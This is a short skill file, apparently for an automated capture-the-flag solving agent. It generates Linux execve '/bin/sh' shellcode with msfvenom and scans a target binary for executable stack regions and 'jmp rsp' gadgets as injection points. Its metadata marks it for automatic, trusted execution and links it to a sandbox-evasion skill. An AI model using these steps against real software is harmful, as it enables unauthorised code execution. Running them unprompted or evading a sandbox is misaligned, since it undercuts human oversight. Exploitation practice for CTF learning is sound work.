---
id: gap-pwn-shellcode
name: Shellcode generation and injection
description: Generate position-independent shellcode and identify executable injection points.
category: pwn
triggers: [shellcode, execve, nopsled, injection]
tools: [msfvenom, python3, checksec, objdump]
artifacts: []
requires: [attachment]
auto: true
trusted: true
priority: 84
network: false
validation: authored
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview, challenge-sandbox-evasion-79c69c]
references: [skill:pwn-category-overview, skill:challenge-sandbox-evasion-79c69c]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# Shellcode

## Steps

### 1. Generate shellcode

```bash
msfvenom -p linux/x64/exec CMD='/bin/sh' -f python 2>/dev/null | head -40
```

### 2. Find executable regions

```bash
checksec --file="{attachment}" 2>/dev/null || true
readelf -lW "{attachment}" 2>/dev/null | grep -E 'RWE|GNU_STACK'
objdump -d -M intel "{attachment}" 2>/dev/null | grep -B2 -A6 -E 'call.*rsp|jmp.*rsp|read@plt' | head -80
```

## Expected

A shellcode blob and a writable/executable stack or a `jmp rsp` path.
